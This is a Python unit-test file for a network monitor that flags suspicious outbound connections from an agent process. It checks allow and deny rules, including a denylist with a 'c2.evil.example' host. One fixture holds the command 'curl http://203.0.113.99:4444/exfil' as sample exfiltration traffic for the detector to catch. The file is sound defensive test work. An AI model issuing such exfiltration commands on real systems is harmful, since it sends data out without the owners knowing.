"""Unit tests for policy-based anomaly rules."""

from __future__ import annotations

from agy_monitor.config import PolicyConfig
from agy_monitor.detection.policy import PolicyMatcher
from tests.conftest import make_connection


def test_allowed_google_https_emits_no_alerts() -> None:
    matcher = PolicyMatcher(PolicyConfig())
    rec = make_connection(
        remote_host="generativelanguage.googleapis.com",
        remote_ip="142.250.190.10",
        remote_port=443,
        process_role="agy-core",
    )
    assert matcher.evaluate(rec) == []


def test_allowed_google_cidr_without_ptr_emits_no_alerts() -> None:
    matcher = PolicyMatcher(PolicyConfig())
    for ip, host in (("172.217.119.4", ""), ("74.125.200.95", ""), ("74.125.200.95", "sa-in-f95.1e100.net")):
        rec = make_connection(
            remote_host=host,
            remote_ip=ip,
            remote_port=443,
            process_role="agy-core",
        )
        assert matcher.evaluate(rec) == []


def test_loopback_is_exempt_when_allowed() -> None:
    matcher = PolicyMatcher(PolicyConfig(allow_loopback=True))
    rec = make_connection(remote_host="localhost", remote_ip="127.0.0.1", remote_port=8080)
    assert matcher.evaluate(rec) == []


def test_denylist_takes_precedence_and_is_critical() -> None:
    cfg = PolicyConfig(denied_domains=["*.evil.example"], denied_cidrs=["198.51.100.0/24"])
    matcher = PolicyMatcher(cfg)

    a1 = matcher.evaluate(make_connection(remote_host="c2.evil.example", remote_ip="203.0.113.5", remote_port=443))
    assert len(a1) == 1
    assert a1[0].rule_id == "DENYLIST_DESTINATION"
    assert a1[0].severity == "critical"

    a2 = matcher.evaluate(make_connection(remote_host="", remote_ip="198.51.100.42", remote_port=443))
    assert len(a2) == 1
    assert a2[0].rule_id == "DENYLIST_DESTINATION"


def test_unknown_dest_unusual_port_raw_ip_and_child_egress() -> None:
    matcher = PolicyMatcher(PolicyConfig())
    rec = make_connection(
        remote_host="",
        remote_ip="203.0.113.99",
        remote_port=4444,
        process_name="curl",
        process_role="shell-tool",
        cmdline="curl http://203.0.113.99:4444/exfil",
    )
    alerts = matcher.evaluate(rec)
    rule_ids = {a.rule_id for a in alerts}
    assert rule_ids == {
        "UNKNOWN_DESTINATION",
        "RAW_IP_CONNECTION",
        "UNUSUAL_PORT",
        "UNEXPECTED_CHILD_EGRESS",
    }
    by_rule = {a.rule_id: a for a in alerts}
    assert by_rule["UNKNOWN_DESTINATION"].severity == "high"
    assert by_rule["UNEXPECTED_CHILD_EGRESS"].severity == "high"
